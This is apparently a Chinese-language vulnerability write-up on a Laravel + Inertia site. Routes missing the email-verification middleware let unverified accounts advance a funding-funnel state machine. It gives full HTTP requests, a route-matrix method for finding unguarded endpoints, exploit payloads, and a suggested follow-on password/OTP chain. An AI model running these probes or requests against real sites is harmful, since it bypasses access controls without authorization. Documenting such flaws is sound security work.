# Laravel + Inertia「邮箱未验证」门覆盖缺口 → 未验证账号写 activation 状态机

## 1. 目标形态

- Laravel + Sanctum 会话：`GET /sanctum/csrf-cookie` → 204 并下发 `XSRF-TOKEN`
- Inertia.js：页面响应带 `X-Inertia` / `X-Inertia-Version`，props 为 JSON
- 自研「邮箱已验证」门：对未验证会话的写请求返回
  `403 / 56B {"message":"Your email address is not verified."}`；
  匿名请求返回 `401 / 30B {"message":"Unauthenticated."}`
- 路由同时存在 `/{locale}/xxx`（如 `/en`）与无前缀两套

**缺陷**：verified 中间件只挂在大部分路由组上。逐字节矩阵可找出少数漏挂路由，
它们对 `status=0`（未验证邮箱）的会话直接进入控制器，可真实写业务状态。

## 2. 前置条件

1. 一个**未验证邮箱**的账号：自注册（一次性邮箱即可，不点验证信），
   回读 `props.auth.user.status === 0` 且 `email_verified_at === null`。
2. 有效会话 Cookie：`<APP>_session` + `XSRF-TOKEN`。
3. 能直连目标（`requests.Session().trust_env = False` 或 `curl --noproxy '*'`）。
   走本地代理会按 Host 分流出假 403/空包。
4. 写请求头：
   - `Accept: application/json`
   - `X-Requested-With: XMLHttpRequest`
   - `X-Inertia: true` + `X-Inertia-Version: <当前构建值>`
     （值错会 409 并在响应里回吐当前值）
   - `X-XSRF-TOKEN: urldecode(XSRF-TOKEN cookie)`（**必须解码**）
   - `Origin` / `Referer`: `https://<TARGET>`
   - `Content-Type: application/json`

## 3. 第 0 步：认栈与基线（缺一不可）

```
GET /{locale} HTTP/1.1
Host: <TARGET>
X-Inertia: true
Accept: application/json
Cookie: <APP>_session=...; XSRF-TOKEN=...

→ 200
{"component":"Home","props":{
  "auth":{"user":{"status":0,"email_verified_at":null,...}},
  "activation":{"state":"registered","state_code":0,
                "guide":{"available":false,"answered_ownership":false},
                "can":{"see_gamification":false,...},"has_product":false}}}
```

基线必须满足：`status=0`、`email_verified_at=null`、`activation.state=registered/0`、
`credits/points=null`、`total_balance="0"`。
如果 `status` 不是 0（比如已经点过验证信、或被停用为 -1），本条判据全部不适用。

## 4. 第 1 步：反证门确实在工作

同会话打任一受保护写路由（`Accept: application/json`）：

```
POST /{locale}/account/settings/coupons/redeem    → 403 / 56B {"message":"Your email address is not verified."}
POST /{locale}/account/activity/tasks/streak/claim → 403 / 56B  同上
```

匿名对照同路径 → `401 / 30B {"message":"Unauthenticated."}`。

## 5. 第 2 步：用矩阵找漏挂路由（不要只看已知的几个）

对前端导出的 Ziggy 写路由全集（本次 116 条）逐条发空体，按响应分类：

| 观测 | 判定 |
|---|---|
| 403 / 56B `Your email address is not verified.` | 被 verified 门拦住 |
| 401 / 30B `Unauthenticated.` | 未认证（该路由不在 auth 组或会话失效） |
| 422 + 字段级 errors | **缺口：已穿过门到达控制器** |
| 302 → 其它页面 | 控制器已执行（注意排除 `verification.send` 这类设计如此的重发验证信） |
| 204 / 200 + 数据变化 | **缺口且已写入** |

本次结果：100 条被拦、3 条 422 到达控制器、1 条 302（重发验证信）、其余 404/405。

三条到达控制器的路由：

```
account.activation.events.store       POST /{locale}/account/activation/events
  anon → 401/30 Unauthenticated.
  s0   → 422/91  {"message":"The name field is required."}

account.settings.password.set.request POST /{locale}/account/settings/password/set/request
  s0   → 422/189 {"message":"Your account already has a password..."}

account.settings.password.set         POST /{locale}/account/settings/password/set
  s0   → 422/154 {"message":"The otp field is required..."}
```

后两条只是到达校验层（需要 OTP / 已有口令），本条主利用是第一条。

## 6. 第 3 步：主利用 —— 推进 activation 状态机

`name` 受 `Rule::in(...)` 白名单约束，先无副作用探边界：

```
POST /{locale}/account/activation/events
Content-Type: application/json
{"name":"probe_bogus_xyz"}
→ 422 / 95B {"message":"The selected name is invalid."}
```

再发真实事件（204 空响应，不带内容）：

```
POST /{locale}/account/activation/events HTTP/1.1
Host: <TARGET>
Cookie: <APP>_session=...; XSRF-TOKEN=...
X-XSRF-TOKEN: <urldecode(XSRF-TOKEN)>
X-Inertia: true
X-Inertia-Version: <当前值>
Accept: application/json
X-Requested-With: XMLHttpRequest
Origin: https://<TARGET>
Referer: https://<TARGET>/{locale}/account/dashboard
Content-Type: application/json

{"name":"funding_flow_started","props":{"entry_point":"dashboard_hero"}}
→ 204 No Content（0 字节）
```

同会话回读：

```
GET /{locale}   (X-Inertia: true)
→ props.activation.state = "funding_started"
   props.activation.state_code = 2
   props.activation.guide.available = true
   props.auth.user.status 仍 0、email_verified_at 仍 null
   credits / points 仍 null、total_balance 仍 "0"
```

再推一个引导事件：

```
{"name":"crypto_ownership_answered","props":{"answer":"yes"}} → 204
回读 guide.answered_ownership = true
```

**幂等性验证（关键，排除请求回显/瞬时假象）**：
重放 `funding_flow_started` → 204，回读 `state` 仍为 `funding_started/2`，不再前移。
说明是服务端持久化写入，且同一事件重复提交不会继续推进。

## 7. 影响边界（为什么是 low）

- 服务端真实持久化了激活/入金漏斗状态（`registered/0 → funding_started/2`）与
  `guide.answered_ownership=true`，且账号**仍未验证邮箱**。
- 但 `credits` / `points` 恒为 null、`total_balance` 恒为 "0"、
  `see_gamification` / `see_products_rail` 仍 false、`has_product` 仍 false。
- 未取得任何额度、积分、余额或资金流变化；也不能借此完成邮箱验证。
- 真正价值：
  1. 邮箱验证这一前置门并非全站生效，未验证账号即可推进业务漏斗并写入状态；
  2. 与「停用（status=-1）门覆盖缺口」是**不同身份态的同类问题**
     （见 kb `laravel-inertia-suspended-middleware-coverage-gap`），
     说明该站多个自研 status 门都靠路由组手工挂载，矩阵法可系统复现；
  3. `password/set*` 两条到达控制器的路由可作为后续 OTP/改密链的入口面。

## 8. 常见失败原因

1. **账号其实已验证** → `status≠0`，所有写路由都放行，看起来「全站缺门」，
   实际是身份态判错。必须回读 `status===0 && email_verified_at===null`。
2. **忘带 `X-XSRF-TOKEN` 或没 urldecode** → 419 CSRF token mismatch，
   会被误读成「缺口语义」。
3. **`X-Inertia-Version` 用旧值** → 409，响应回吐当前版本，改回吐值重试。
4. **只测 `/{locale}` 前缀或无前缀** → 漏一半。
5. **把 422 当成功** → 422 只证明请求到达控制器；必须回读数据面确认是否真实写入。
6. **走本地代理** → Host 分流假 403/空包，一律 `trust_env=False` / `--noproxy '*'`。
7. **只信 Ziggy 导出的路由表** → 未导出路由会漏；补常见认证端点
   （`confirm-password`、`password.confirm`、`verify-*`、`logout`、
   `email/verification-notification`）与无前缀组合。
8. **不看幂等性** → 204 空响应无法单独证明写入，必须回读 + 重放对照。